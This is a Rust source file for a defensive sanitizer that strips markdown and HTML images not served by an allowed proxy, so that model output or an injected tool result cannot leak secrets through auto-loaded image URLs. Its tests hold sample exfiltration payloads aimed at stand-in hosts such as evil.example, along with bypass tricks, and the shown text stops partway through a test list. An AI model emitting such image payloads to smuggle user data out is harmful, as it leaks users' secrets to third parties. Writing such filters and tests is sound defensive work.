//! Markdown image exfiltration sanitizer.
//!
//! Renderers fetch `![alt](url)` and `<img src="url">` automatically, so an untrusted model or
//! injected tool result can leak secrets through a URL. Only images served by the configured
//! proxy prefix survive; everything else is removed before the markdown is rendered.

fn byte_at(text: &str, index: usize) -> Option<u8> {
    text.as_bytes().get(index).copied()
}

/// Slice access that never panics on a bad range.
fn span(text: &str, start: usize, end: usize) -> &str {
    text.get(start..end).unwrap_or("")
}

fn eq_ci_at(text: &str, index: usize, needle: &[u8]) -> bool {
    text.as_bytes()
        .get(index..index.saturating_add(needle.len()))
        .is_some_and(|slice| slice.eq_ignore_ascii_case(needle))
}

fn contains_ci(text: &str, needle: &str) -> bool {
    text.to_ascii_lowercase()
        .contains(&needle.to_ascii_lowercase())
}

fn is_allowed(destination: &str, allowed_proxy_prefix: &str) -> bool {
    // An empty prefix must fail closed, and host-prefix/userinfo tricks like
    // `https://proxy.local.evil.com/...` or `https://proxy.local@evil.com/...` must be rejected.
    let prefix = allowed_proxy_prefix.trim();
    if prefix.is_empty()
        || destination
            .bytes()
            .any(|b| b.is_ascii_control() || b.is_ascii_whitespace())
    {
        return false;
    }
    let Some(rest) = destination.strip_prefix(prefix) else {
        return false;
    };
    let boundary_ok = prefix.ends_with('/')
        || rest.is_empty()
        || rest.starts_with('/')
        || rest.starts_with('?')
        || rest.starts_with('#');
    if !boundary_ok {
        return false;
    }
    // Reject `@` in the authority portion of absolute URLs.
    if let Some(after_scheme) = destination.split_once("://").map(|(_, r)| r) {
        let authority = after_scheme.split(['/', '?', '#']).next().unwrap_or("");
        if authority.contains('@') {
            return false;
        }
    }
    true
}

struct ImageConstruct {
    end: usize,
    destination: Option<String>,
}

fn find_bracket_close(text: &str, open: usize) -> Option<usize> {
    let mut index = open + 1;
    let mut depth = 1usize;
    while index < text.len() {
        match byte_at(text, index) {
            Some(b'\\') => index += 2,
            Some(b'[') => {
                depth += 1;
                index += 1;
            }
            Some(b']') => {
                depth -= 1;
                if depth == 0 {
                    return Some(index);
                }
                index += 1;
            }
            Some(_) => index += 1,
            None => return None,
        }
    }
    None
}

fn find_paren_close(text: &str, open: usize) -> Option<(usize, usize)> {
    let mut index = open + 1;
    let mut depth = 1usize;
    let mut quote: Option<u8> = None;
    while index < text.len() {
        let byte = byte_at(text, index)?;
        if byte == b'\\' {
            index += 2;
            continue;
        }
        if let Some(quote_byte) = quote {
            if byte == quote_byte {
                quote = None;
            }
            index += 1;
            continue;
        }
        match byte {
            b'"' | b'\'' => {
                quote = Some(byte);
                index += 1;
            }
            b'(' => {
                depth += 1;
                index += 1;
            }
            b')' => {
                depth -= 1;
                if depth == 0 {
                    return Some((index, index + 1));
                }
                index += 1;
            }
            _ => index += 1,
        }
    }
    None
}

/// Extracts the first URL token from an inline image destination, honoring `<...>` form.
fn parse_destination(text: &str, from: usize, to: usize) -> Option<String> {
    let mut index = from;
    while index < to && byte_at(text, index).is_some_and(|byte| byte.is_ascii_whitespace()) {
        index += 1;
    }
    if byte_at(text, index) == Some(b'<') {
        let mut end = index + 1;
        while end < to && byte_at(text, end) != Some(b'>') {
            end += 1;
        }
        if end >= to {
            return None;
        }
        return Some(span(text, index + 1, end).to_owned());
    }
    let mut end = index;
    while end < to && !byte_at(text, end).is_some_and(|byte| byte.is_ascii_whitespace()) {
        end += 1;
    }
    if end == index {
        None
    } else {
        Some(span(text, index, end).to_owned())
    }
}

/// Parses `![alt](url)` and `![alt][ref]`. Reference images have no verifiable destination here,
/// so they are reported with no destination and get stripped.
fn find_image_construct(text: &str, start: usize) -> Option<ImageConstruct> {
    let mut index = start + 2;
    let mut depth = 1usize;
    let mut alt_end = None;
    while index < text.len() {
        match byte_at(text, index) {
            Some(b'\\') => index += 2,
            Some(b'[') => {
                depth += 1;
                index += 1;
            }
            Some(b']') => {
                depth -= 1;
                if depth == 0 {
                    alt_end = Some(index);
                    index += 1;
                    break;
                }
                index += 1;
            }
            Some(_) => index += 1,
            None => return None,
        }
    }
    let alt_end = alt_end?;

    match byte_at(text, index) {
        Some(b'(') => {
            let (close, end) = find_paren_close(text, index)?;
            Some(ImageConstruct {
                end,
                destination: parse_destination(text, index + 1, close),
            })
        }
        Some(b'[') => {
            let close = find_bracket_close(text, index)?;
            Some(ImageConstruct {
                end: close + 1,
                destination: None,
            })
        }
        // Shortcut reference images (`![label]` resolved via `[label]: url` elsewhere) fail closed.
        _ => Some(ImageConstruct {
            end: alt_end + 1,
            destination: None,
        }),
    }
}

fn match_media_tag_name(text: &str, start: usize) -> Option<&'static str> {
    const MEDIA_TAGS: &[&str] = &[
        "img", "image", "video", "source", "iframe", "object", "embed", "audio", "link",
    ];
    for &tag in MEDIA_TAGS {
        let prefix_len = 1 + tag.len();
        if eq_ci_at(text, start + 1, tag.as_bytes())
            && byte_at(text, start + prefix_len)
                .is_some_and(|byte| byte.is_ascii_whitespace() || byte == b'>' || byte == b'/')
        {
            return Some(tag);
        }
    }
    None
}

fn find_tag_end(text: &str, start: usize) -> Option<usize> {
    let mut index = start + 1;
    let mut quote: Option<u8> = None;
    while index < text.len() {
        let byte = byte_at(text, index)?;
        if let Some(quote_byte) = quote {
            if byte == quote_byte {
                quote = None;
            }
            index += 1;
            continue;
        }
        match byte {
            b'"' | b'\'' => {
                quote = Some(byte);
                index += 1;
            }
            b'>' => return Some(index + 1),
            _ => index += 1,
        }
    }
    None
}

/// Parses HTML tag attributes properly respecting quotes so `src=` inside `alt="..."` is never
/// mistaken for a real `src` attribute.
fn parse_html_attributes(inner: &str) -> Option<Vec<(String, String)>> {
    let bytes = inner.as_bytes();
    let mut i = 0usize;
    // Skip tag name
    while i < bytes.len()
        && !byte_at(inner, i).is_some_and(|b| b.is_ascii_whitespace() || b == b'/')
    {
        i += 1;
    }
    let mut attrs = Vec::new();
    while i < bytes.len() {
        while i < bytes.len()
            && byte_at(inner, i).is_some_and(|b| b.is_ascii_whitespace() || b == b'/')
        {
            i += 1;
        }
        if i >= bytes.len() {
            break;
        }
        let name_start = i;
        while i < bytes.len()
            && !byte_at(inner, i).is_some_and(|b| b.is_ascii_whitespace() || b == b'=' || b == b'/')
        {
            i += 1;
        }
        let name = span(inner, name_start, i).to_ascii_lowercase();
        if name.is_empty() {
            return None;
        }
        while i < bytes.len() && byte_at(inner, i).is_some_and(|b| b.is_ascii_whitespace()) {
            i += 1;
        }
        let value = if byte_at(inner, i) == Some(b'=') {
            i += 1;
            while i < bytes.len() && byte_at(inner, i).is_some_and(|b| b.is_ascii_whitespace()) {
                i += 1;
            }
            match byte_at(inner, i) {
                Some(quote @ (b'"' | b'\'')) => {
                    i += 1;
                    let val_start = i;
                    while i < bytes.len() && byte_at(inner, i) != Some(quote) {
                        i += 1;
                    }
                    if i >= bytes.len() {
                        return None;
                    }
                    let v = span(inner, val_start, i).to_owned();
                    i += 1;
                    v
                }
                Some(_) => {
                    let val_start = i;
                    while i < bytes.len()
                        && !byte_at(inner, i).is_some_and(|b| b.is_ascii_whitespace() || b == b'>')
                    {
                        i += 1;
                    }
                    span(inner, val_start, i).to_owned()
                }
                None => return None,
            }
        } else {
            String::new()
        };
        attrs.push((name, value));
    }
    Some(attrs)
}

fn img_tag_is_allowed(inner: &str, allowed_proxy_prefix: &str) -> bool {
    let Some(attrs) = parse_html_attributes(inner) else {
        return false;
    };
    let mut src_value: Option<&str> = None;
    for (name, value) in &attrs {
        if name.starts_with("on")
            || name == "srcset"
            || name == "style"
            || contains_ci(value, "url(")
        {
            return false;
        }
        if name == "src" {
            if src_value.is_some() {
                // Duplicate `src` attributes fail closed.
                return false;
            }
            src_value = Some(value.as_str());
        }
    }
    src_value.is_some_and(|src| is_allowed(src, allowed_proxy_prefix))
}

/// The artifact element whose source renders only in a network-less sandbox, so prose rules
/// must never rewrite it: a document's own `<img>` is content, not a tracking pixel.
const ARTIFACT_OPEN_NAME: &str = "rantai-artifact";

fn starts_with_ci(text: &str, needle: &str) -> bool {
    text.get(..needle.len())
        .is_some_and(|head| head.eq_ignore_ascii_case(needle))
}

/// Whether `suffix` could still grow into `needle` (case-insensitively) as more text arrives.
fn could_grow_into(suffix: &str, needle: &str) -> bool {
    suffix.len() <= needle.len()
        && needle
            .get(..suffix.len())
            .is_some_and(|head| head.eq_ignore_ascii_case(suffix))
}

enum ArtifactOpen {
    /// A complete, well-formed opening tag ending just past its `>`; self-closing forms do not
    /// open an element.
    Complete {
        end: usize,
        self_closing: bool,
    },
    /// The text so far could still become an opening tag; a streaming caller holds it back.
    Incomplete,
    NotArtifact,
}

/// Parses a `<rantai-artifact ...>` opening tag at `start` (which must point at `<`).
///
/// An opening tag is well-formed only when a `>` closes it outside quotes and no `<` appears
/// outside quotes first. As in the web parser (`artifactTags.ts`), a quote opens only after `=`
/// and ends at a line break, so both see the same source. Anything else is ordinary prose text, so a malformed opening can never
/// smuggle an unsanitized image into prose.
fn artifact_open_at(text: &str, start: usize) -> ArtifactOpen {
    let rest = text.get(start..).unwrap_or("");
    let open_needle = format!("<{ARTIFACT_OPEN_NAME}");
    if !starts_with_ci(rest, &open_needle) {
        return if could_grow_into(rest, &open_needle) {
            ArtifactOpen::Incomplete
        } else {
            ArtifactOpen::NotArtifact
        };
    }
    let after_name = start + open_needle.len();
    match byte_at(text, after_name) {
        None => return ArtifactOpen::Incomplete,
        Some(b'>') => {
            return ArtifactOpen::Complete {
                end: after_name + 1,
                self_closing: false,
            };
        }
        Some(byte) if byte.is_ascii_whitespace() || byte == b'/' => {}
        Some(_) => return ArtifactOpen::NotArtifact,
    }
    let mut index = after_name;
    let mut quote: Option<u8> = None;
    while index < text.len() {
        let byte = byte_at(text, index).unwrap_or(0);
        if let Some(active) = quote {
            if byte == active || byte == b'\n' {
                quote = None;
            }
        } else {
            match byte {
                b'"' | b'\'' if span(text, after_name, index).trim_end().ends_with('=') => {
                    quote = Some(byte);
                }
                b'<' => return ArtifactOpen::NotArtifact,
                b'>' => {
                    let self_closing = span(text, after_name, index).trim_end().ends_with('/');
                    return ArtifactOpen::Complete {
                        end: index + 1,
                        self_closing,
                    };
                }
                _ => {}
            }
        }
        index += 1;
    }
    ArtifactOpen::Incomplete
}

enum ArtifactClose {
    Complete(usize),
    Incomplete,
    No,
}

/// Parses a `</rantai-artifact ...>` closing tag at `start` (which must point at `<`).
fn artifact_close_at(text: &str, start: usize) -> ArtifactClose {
    let rest = text.get(start..).unwrap_or("");
    let needle = format!("</{ARTIFACT_OPEN_NAME}");
    if !starts_with_ci(rest, &needle) {
        return if could_grow_into(rest, &needle) {
            ArtifactClose::Incomplete
        } else {
            ArtifactClose::No
        };
    }
    let after_name = start + needle.len();
    match byte_at(text, after_name) {
        None => ArtifactClose::Incomplete,
        Some(b'>') => ArtifactClose::Complete(after_name + 1),
        Some(byte) if byte.is_ascii_whitespace() || byte == b'/' => {
            match text.get(after_name..).and_then(|tail| tail.find('>')) {
                Some(relative) => ArtifactClose::Complete(after_name + relative + 1),
                None => ArtifactClose::Incomplete,
            }
        }
        Some(_) => ArtifactClose::No,
    }
}

/// Whether the text at `start` could still become a media tag as more text arrives.
fn could_be_media_tag(text: &str, start: usize) -> bool {
    let rest = text.get(start..).unwrap_or("");
    [
        "img", "image", "video", "source", "iframe", "object", "embed", "audio", "link",
    ]
    .iter()
    .any(|tag| could_grow_into(rest, &format!("<{tag}")))
}

/// What the text at a scan position belongs to.
#[derive(Clone, Copy, PartialEq, Eq)]
enum Mode {
    Prose,
    Artifact,
    /// Inside a fenced block opened by this many backticks.
    Fence(usize),
}

struct ScanOutcome {
    consumed: usize,
    mode: Mode,
    next_line_start: bool,
}

/// The end of the line starting at `start`, and whether its line break is there.
fn line_end(text: &str, start: usize) -> (usize, bool) {
    match text.get(start..).and_then(|rest| rest.find('\n')) {
        Some(relative) => (start + relative + 1, true),
        None => (text.len(), false),
    }
}

/// The end of the backtick run that closes a fence of `run_len` on the line at `start`. Any
/// indent closes it: a renderer that does not agree still shows the rest as code.
fn fence_close_at(text: &str, start: usize, run_len: usize) -> Option<usize> {
    let (end, _) = line_end(text, start);
    let line = span(text, start, end);
    let indent = line.len() - line.trim_start().len();
    let run = line.trim_start().bytes().take_while(|b| *b == b'`').count();
    (run >= run_len).then_some(start + indent + run)
}

/// Scans `text`, appending its sanitized form to `output`.
///
/// With `final_ = false` the scan stops before the first construct a later chunk could still
/// change (an unfinished image, tag, escape, code span, or artifact tag) and reports it as
/// unconsumed; everything before it is already decided exactly as a whole-text scan decides it.
/// With `final_ = true` the whole text is consumed, unmatched constructs included.
/// `line_start` says whether the start of `text` sits at a line start in the wider stream.
fn scan_into(
    text: &str,
    allowed_proxy_prefix: &str,
    output: &mut String,
    final_: bool,
    mode: Mode,
    line_start: bool,
) -> ScanOutcome {
    let mut index = 0usize;
    let mut mode = mode;

    while index < text.len() {
        if let Mode::Fence(run_len) = mode {
            // Code shows as it is written. Only the start of a line can end the block, so that is
            // all a stream has to wait for.
            let at_line_start = if index == 0 {
                line_start
            } else {
                byte_at(text, index - 1) == Some(b'\n')
            };
            let (end, whole_line) = line_end(text, index);
            if at_line_start {
                let undecided = span(text, index, end)
                    .trim_start()
                    .bytes()
                    .all(|byte| byte == b'`');
                if undecided && !whole_line && !final_ {
                    break;
                }
                if let Some(close) = fence_close_at(text, index, run_len) {
                    output.push_str(span(text, index, close));
                    index = close;
                    mode = Mode::Prose;
                    continue;
                }
            }
            output.push_str(span(text, index, end));
            index = end;
            continue;
        }

        if mode == Mode::Artifact {
            // Artifact source passes through byte for byte until its closing tag.
            let Some(relative) = text.get(index..).and_then(|rest| rest.find('<')) else {
                output.push_str(span(text, index, text.len()));
                index = text.len();
                break;
            };
            let lt = index + relative;
            match artifact_close_at(text, lt) {
                ArtifactClose::Complete(end) => {
                    output.push_str(span(text, index, end));
                    index = end;
                    mode = Mode::Prose;
                }
                ArtifactClose::Incomplete if !final_ => {
                    output.push_str(span(text, index, lt));
                    index = lt;
                    break;
                }
                ArtifactClose::Incomplete => {
                    output.push_str(span(text, index, text.len()));
                    index = text.len();
                }
                ArtifactClose::No => {
                    output.push_str(span(text, index, lt + 1));
                    index = lt + 1;
                }
            }
            continue;
        }

        if byte_at(text, index) == Some(b'\\') {
            if index + 1 >= text.len() && !final_ {
                break;
            }
            let next_len = text
                .get(index + 1..)
                .and_then(|rest| rest.chars().next())
                .map_or(0, char::len_utf8);
            let advance = 1 + next_len;
            output.push_str(span(text, index, index + advance));
            index += advance;
            continue;
        }

        // Code spans follow CommonMark: inline spans require an exact matching backtick count and
        // cannot cross a blank line; a fenced block (3+ backticks at line start) runs to its closing
        // fence, or to the end when there is none.
        if byte_at(text, index) == Some(b'`') {
            let mut run_end = index;
            while byte_at(text, run_end) == Some(b'`') {
                run_end += 1;
            }
            let run_len = run_end - index;
            let at_line_start = if index == 0 {
                line_start
            } else {
                byte_at(text, index - 1) == Some(b'\n')
            };
            if run_end >= text.len() && !final_ {
                break;
            }
            if run_len >= 3 && at_line_start {
                // The rest of the opening line can still close a one-line code span.
                let (end, whole_line) = line_end(text, run_end);
                if !span(text, run_end, end).contains('`') {
                    if !whole_line && !final_ {
                        break;
                    }
                    output.push_str(span(text, index, end));
                    index = end;
                    mode = Mode::Fence(run_len);
                    continue;
                }
            }
            let mut search = run_end;
            let mut close_end = None;
            let mut blank_line = false;
            while search < text.len() {
                if (byte_at(text, search) == Some(b'\n')
                    && byte_at(text, search + 1) == Some(b'\n'))
                    || (byte_at(text, search) == Some(b'\r')
                        && byte_at(text, search + 1) == Some(b'\n')
                        && byte_at(text, search + 2) == Some(b'\r')
                        && byte_at(text, search + 3) == Some(b'\n'))
                {
                    blank_line = true;
                    break;
                }
                if byte_at(text, search) == Some(b'`') {
                    let mut candidate = search;
                    while byte_at(text, candidate) == Some(b'`') {
                        candidate += 1;
                    }
                    // The run may still grow with the next chunk, and then it closes nothing.
                    if candidate >= text.len() && !final_ {
                        break;
                    }
                    if candidate - search == run_len {
                        close_end = Some(candidate);
                        break;
                    }
                    search = candidate;
                } else {
                    search += 1;
                }
            }
            if let Some(end) = close_end {
                output.push_str(span(text, index, end));
                index = end;
                continue;
            }
            // A later chunk can still close this span unless an inline span already met the
            // blank line that ends it for good.
            if !final_ && !blank_line {
                break;
            }
            // Unmatched backtick run: emit literally so a stray backtick can never swallow images.
            output.push_str(span(text, index, run_end));
            index = run_end;
            continue;
        }

        if byte_at(text, index) == Some(b'!') {
            if index + 1 >= text.len() {
                if !final_ {
                    break;
                }
                output.push('!');
                index += 1;
                continue;
            }
            if byte_at(text, index + 1) == Some(b'[')
                && find_image_construct(text, index).is_none()
                && !final_
            {
                // No closing bracket/paren yet: a later chunk decides this construct.
                break;
            }
            if byte_at(text, index + 1) == Some(b'[')
                && let Some(construct) = find_image_construct(text, index)
            {
                // A construct ending exactly at the buffer end may still change shape: a
                // shortcut reference can yet gain its `(url)`.
                if !final_ && construct.end >= text.len() {
                    break;
                }
                if construct
                    .destination
                    .as_deref()
                    .is_some_and(|url| is_allowed(url, allowed_proxy_prefix))
                {
                    output.push_str(span(text, index, construct.end));
                }
                index = construct.end;
                continue;
            }
            output.push('!');
            index += 1;
            continue;
        }

        if byte_at(text, index) == Some(b'<') {
            match artifact_open_at(text, index) {
                ArtifactOpen::Complete { end, self_closing } => {
                    output.push_str(span(text, index, end));
                    index = end;
                    if !self_closing {
                        mode = Mode::Artifact;
                    }
                    continue;
                }
                ArtifactOpen::Incomplete if !final_ => break,
                ArtifactOpen::Incomplete | ArtifactOpen::NotArtifact => {}
            }
            if let Some(tag_name) = match_media_tag_name(text, index)
                && let Some(end) = find_tag_end(text, index)
            {
                if tag_name == "img"
                    && img_tag_is_allowed(span(text, index + 1, end - 1), allowed_proxy_prefix)
                {
                    output.push_str(span(text, index, end));
                }
                index = end;
                continue;
            }
            if !final_
                && match_media_tag_name(text, index)
                    .is_some_and(|_| find_tag_end(text, index).is_none())
            {
                break;
            }
            if !final_ && could_be_media_tag(text, index) {
                break;
            }
            output.push('<');
            index += 1;
            continue;
        }

        if let Some(ch) = text.get(index..).and_then(|rest| rest.chars().next()) {
            output.push(ch);
            index += ch.len_utf8();
        }
    }

    let next_line_start = if index == 0 {
        line_start
    } else {
        byte_at(text, index - 1) == Some(b'\n')
    };
    ScanOutcome {
        consumed: index,
        mode,
        next_line_start,
    }
}

/// Removes every markdown or HTML image whose destination is not served by
/// `allowed_proxy_prefix`. Escaped `![` sequences are preserved as ordinary text. The source
/// inside a well-formed `<rantai-artifact>` element passes unchanged: it renders only in a
/// network-less sandbox, so an image there is document content, not prose tracking.
#[must_use]
pub fn sanitize_markdown_images(md: &str, allowed_proxy_prefix: &str) -> String {
    let mut output = String::with_capacity(md.len());
    scan_into(
        md,
        allowed_proxy_prefix,
        &mut output,
        true,
        Mode::Prose,
        true,
    );
    output
}

/// Streaming form of [`sanitize_markdown_images`] for token deltas.
///
/// [`Self::push`] returns everything already decided and holds back only the tail a later chunk
/// could still change (an unfinished image, tag, escape, code span, or artifact tag); the
/// concatenation of every `push` plus [`Self::flush`] equals sanitizing the whole text at once,
/// however the text was split. [`Self::finish_step`] closes an artifact the step left open so
/// it cannot swallow the next step's text.
pub struct StreamingImageSanitizer<'a> {
    allowed_proxy_prefix: &'a str,
    pending: String,
    mode: Mode,
    line_start: bool,
}

impl<'a> StreamingImageSanitizer<'a> {
    #[must_use]
    pub fn new(allowed_proxy_prefix: &'a str) -> Self {
        Self {
            allowed_proxy_prefix,
            pending: String::new(),
            mode: Mode::Prose,
            line_start: true,
        }
    }

    /// Whether the text emitted so far opened an artifact that no closing tag has ended.
    #[must_use]
    pub const fn in_artifact(&self) -> bool {
        matches!(self.mode, Mode::Artifact)
    }

    pub fn push(&mut self, chunk: &str) -> String {
        self.pending.push_str(chunk);
        let mut output = String::new();
        let outcome = scan_into(
            &self.pending,
            self.allowed_proxy_prefix,
            &mut output,
            false,
            self.mode,
            self.line_start,
        );
        self.pending.drain(..outcome.consumed);
        self.mode = outcome.mode;
        self.line_start = outcome.next_line_start;
        output
    }

    /// Ends one model step. An artifact still open is closed synthetically (the closing tag is
    /// returned for the caller to emit through the same guards as any other delta), so the next
    /// step's prose is prose again. Held artifact text is released unchanged first.
    pub fn finish_step(&mut self) -> String {
        if !self.in_artifact() {
            return String::new();
        }
        // Held artifact text (at most a partial closing tag) passes unchanged, then the
        // synthetic close ends the element. Prose held back is untouched: it is not final yet.
        let mut output = std::mem::take(&mut self.pending);
        output.push_str("</rantai-artifact>");
        self.mode = Mode::Prose;
        self.line_start = false;
        output
    }

    /// Flushes the held tail with whole-text semantics; call once at the end of the stream.
    pub fn flush(&mut self) -> String {
        let mut output = String::new();
        let outcome = scan_into(
            &self.pending,
            self.allowed_proxy_prefix,
            &mut output,
            true,
            self.mode,
            self.line_start,
        );
        self.pending.drain(..outcome.consumed);
        self.mode = outcome.mode;
        self.line_start = outcome.next_line_start;
        output
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const PROXY: &str = "https://img-proxy.rantaiusercontent.com/";

    #[test]
    fn external_markdown_images_are_stripped() {
        let md = "Before ![leak](https://evil.com/leak?q=secret) after.";
        assert_eq!(sanitize_markdown_images(md, PROXY), "Before  after.");

        let md = "![x](http://evil.example/a.png)";
        assert_eq!(sanitize_markdown_images(md, PROXY), "");
    }

    #[test]
    fn allowed_proxy_markdown_images_pass_unchanged() {
        let md = format!("![chart]({PROXY}chart.png)");
        assert_eq!(sanitize_markdown_images(&md, PROXY), md);

        let md = format!("![chart](<{PROXY}chart.png> \"A chart\")");
        assert_eq!(sanitize_markdown_images(&md, PROXY), md);
    }

    #[test]
    fn html_img_tags_with_external_src_are_stripped() {
        let md = "<img src=\"https://evil.com/leak?q=secret\" alt=\"x\">";
        assert_eq!(sanitize_markdown_images(md, PROXY), "");

        let md = "<IMG SRC='http://evil.example/a.png' />";
        assert_eq!(sanitize_markdown_images(md, PROXY), "");

        let md = "<img src=https://evil.example/a.png>";
        assert_eq!(sanitize_markdown_images(md, PROXY), "");
    }

    #[test]
    fn allowed_html_img_tags_pass_unchanged() {
        let md = format!("<img src=\"{PROXY}logo.png\" alt=\"logo\">");
        assert_eq!(sanitize_markdown_images(&md, PROXY), md);

        let md = format!("<img class=\"thumb\" src='{PROXY}logo.png' />");
        assert_eq!(sanitize_markdown_images(&md, PROXY), md);
    }

    #[test]
    fn alternate_exfiltration_channels_are_neutralized() {
        let srcset =
            format!("<img src=\"{PROXY}ok.png\" srcset=\"https://evil.example/leak.png 2x\">");
        assert_eq!(sanitize_markdown_images(&srcset, PROXY), "");

        let handler =
            format!("<img src=\"{PROXY}ok.png\" onerror=\"fetch('https://evil.example')\">");
        assert_eq!(sanitize_markdown_images(&handler, PROXY), "");

        let css =
            format!("<img src=\"{PROXY}ok.png\" style=\"background:url(https://evil.example)\">");
        assert_eq!(sanitize_markdown_images(&css, PROXY), "");
    }

    #[test]
    fn reference_images_and_encoded_or_scheme_mismatched_urls_are_stripped() {
        assert_eq!(sanitize_markdown_images("![alt][ref]", PROXY), "");
        assert_eq!(
            sanitize_markdown_images(
                "![alt](HTTPS://IMG-PROXY.RANTAICONTENTUSER.COM/a.png)",
                PROXY
            ),
            ""
        );
        assert_eq!(
            sanitize_markdown_images("![alt](data:image/png;base64,xxx)", PROXY),
            ""
        );
        assert_eq!(
            sanitize_markdown_images("![alt](javascript:alert(1))", PROXY),
            ""
        );
    }

    #[test]
    fn multiple_images_are_handled_independently() {
        let md = format!(
            "![bad](https://evil.example/a.png) keep ![good]({PROXY}ok.png) \
             <img src=\"https://evil.example/b.png\"> tail"
        );
        assert_eq!(
            sanitize_markdown_images(&md, PROXY),
            format!(" keep ![good]({PROXY}ok.png)  tail")
        );
    }

    #[test]
    fn escaped_image_syntax_survives_as_text() {
        let md = r"\![alt](https://evil.example/a.png)";
        assert_eq!(sanitize_markdown_images(md, PROXY), md);
    }

    #[test]
    fn empty_prefix_and_empty_input_fail_closed() {
        assert_eq!(sanitize_markdown_images("", PROXY), "");
        assert_eq!(
            sanitize_markdown_images("![x](https://evil.example/a.png)", ""),
            ""
        );
        assert_eq!(
            sanitize_markdown_images("<img src=\"https://evil.example/a.png\">", ""),
            ""
        );
    }

    #[test]
    fn plain_links_and_text_are_untouched() {
        let md = "Read [docs](https://docs.example.com) and `![not](https://evil.example/a.png)`.";
        assert_eq!(sanitize_markdown_images(md, PROXY), md);
    }

    #[test]
    fn h5_shortcut_reference_images_are_stripped() {
        let md = "![leak]\n\n[leak]: https://evil.example/?d=SECRET";
        let sanitized = sanitize_markdown_images(md, PROXY);
        assert!(
            !sanitized.contains("![leak]"),
            "shortcut reference image must be stripped: {sanitized}"
        );
    }

    #[test]
    fn h5_code_span_bypasses_do_not_hide_external_images() {
        // Cross-paragraph backtick cannot open a single CommonMark code span.
        let cross_para = "`\n\n![x](https://evil.example/?d=S)\n\n`";
        let sanitized = sanitize_markdown_images(cross_para, PROXY);
        assert!(
            !sanitized.contains("https://evil.example"),
            "cross-paragraph backtick bypass must be stripped: {sanitized}"
        );

        // Mismatched backtick lengths (` vs ``) do not close a code span.
        let mismatched = "`![x](https://evil.example/leak)``";
        let sanitized_mismatch = sanitize_markdown_images(mismatched, PROXY);
        assert!(
            !sanitized_mismatch.contains("https://evil.example"),
            "mismatched backtick bypass must be stripped: {sanitized_mismatch}"
        );
    }

    #[test]
    fn h5_quoted_attribute_spoofing_and_non_img_media_tags_are_stripped() {
        let spoofed = format!("<img alt=\"x src={PROXY}a.png\" src=\"https://evil.example/leak\">");
        assert_eq!(sanitize_markdown_images(&spoofed, PROXY), "");

        let svg_image =
            "<image href=\"https://evil.example/x.png\" src=\"https://evil.example/x.png\">";
        assert_eq!(sanitize_markdown_images(svg_image, PROXY), "");

        let video = "<video poster=\"https://evil.example/p.png\">";
        assert_eq!(sanitize_markdown_images(video, PROXY), "");

        let source = "<source srcset=\"https://evil.example/s.png\">";
        assert_eq!(sanitize_markdown_images(source, PROXY), "");

        let iframe = "<iframe src=\"https://evil.example/frame\">";
        assert_eq!(sanitize_markdown_images(iframe, PROXY), "");

        let object = "<object data=\"https://evil.example/obj\">";
        assert_eq!(sanitize_markdown_images(object, PROXY), "");
    }

    #[test]
    fn h5_host_prefix_and_userinfo_bypasses_are_rejected() {
        let prefix_no_slash = "https://img-proxy.rantaiusercontent.com";
        let subdomain_evil = "![x](https://img-proxy.rantaiusercontent.com.evil.com/a.png)";
        assert_eq!(
            sanitize_markdown_images(subdomain_evil, prefix_no_slash),
            ""
        );

        let userinfo_evil = "![x](https://img-proxy.rantaiusercontent.com@evil.com/a.png)";
        assert_eq!(sanitize_markdown_images(userinfo_evil, prefix_no_slash), "");

        let legit = "![x](https://img-proxy.rantaiusercontent.com/a.png)";
        assert_eq!(sanitize_markdown_images(legit, prefix_no_slash), legit);
    }

    #[test]
    fn artifact_source_passes_unchanged_but_prose_around_it_is_sanitized() {
        let md = "before <img src='https://evil.example/a.png'> \
                  <rantai-artifact id=\"page\" kind=\"html\" title=\"P\">\
                  <img src='data:image/png;base64,AA=='><h1>![x](data:image/png;base64,AA)</h1>\
                  </rantai-artifact> after ![x](https://evil.example/b.png) done";
        assert_eq!(
            sanitize_markdown_images(md, PROXY),
            "before  <rantai-artifact id=\"page\" kind=\"html\" title=\"P\">\
             <img src='data:image/png;base64,AA=='><h1>![x](data:image/png;base64,AA)</h1>\
             </rantai-artifact> after  done"
        );
    }

    #[test]
    fn a_gt_inside_a_quoted_artifact_title_does_not_end_the_opening_tag() {
        let md = "<rantai-artifact title=\"a > b\" id=\"x\" kind=\"html\">\
                  <img src=\"data:image/png;base64,AA==\"></rantai-artifact>";
        assert_eq!(sanitize_markdown_images(md, PROXY), md);
    }

    #[test]
    fn malformed_or_unclosed_opening_tags_do_not_smuggle_images_into_prose() {
        // A second `<` before the closing `>` means the opening tag never formed.
        let md = "<rantai-artifact id=\"x\" <img src='https://evil.example/a.png'>";
        assert_eq!(
            sanitize_markdown_images(md, PROXY),
            "<rantai-artifact id=\"x\" "
        );
        // No closing `>` at all: what follows is prose and is sanitized as prose.
        let md = "<rantai-artifact id=\"x\" ![x](https://evil.example/a.png)";
        assert_eq!(
            sanitize_markdown_images(md, PROXY),
            "<rantai-artifact id=\"x\" "
        );
        // A longer tag name is a different element entirely.
        let md = "<rantai-artifactx><img src='https://evil.example/a.png'></rantai-artifactx>";
        assert_eq!(
            sanitize_markdown_images(md, PROXY),
            "<rantai-artifactx></rantai-artifactx>"
        );
    }

    fn streamed(chunks: &[&str]) -> String {
        let mut sanitizer = StreamingImageSanitizer::new(PROXY);
        let mut output = String::new();
        for chunk in chunks {
            output.push_str(&sanitizer.push(chunk));
        }
        output.push_str(&sanitizer.flush());
        output
    }

    fn assert_split_invariant(input: &str) {
        let whole = sanitize_markdown_images(input, PROXY);
        let boundaries: Vec<usize> = input
            .char_indices()
            .map(|(index, _)| index)
            .chain(std::iter::once(input.len()))
            .collect();
        for &split in &boundaries {
            assert_eq!(
                streamed(&[span(input, 0, split), span(input, split, input.len())]),
                whole,
                "split at {split} of {input:?}"
            );
        }
        let singles: Vec<&str> = input
            .char_indices()
            .map(|(index, ch)| input.get(index..index + ch.len_utf8()).unwrap_or(""))
            .collect();
        assert_eq!(streamed(&singles), whole, "single chars of {input:?}");
    }

    #[test]
    fn streaming_matches_whole_text_for_every_split() {
        for input in [
            "Before <img src='data:image/png;base64,AA=='/> after.",
            "![leak](https://evil.example/?d=1) and ![ok](https://img-proxy.rantaiusercontent.com/ok.png) tail",
            "<rantai-artifact id=\"x\" kind=\"html\" title=\"T\"><img src=\"data:image/png;base64,AA==\"></rantai-artifact> ![x](https://evil.example/a.png)",
            "<rantai-artifact id=\"x\" <img src='https://evil.example/a.png'>",
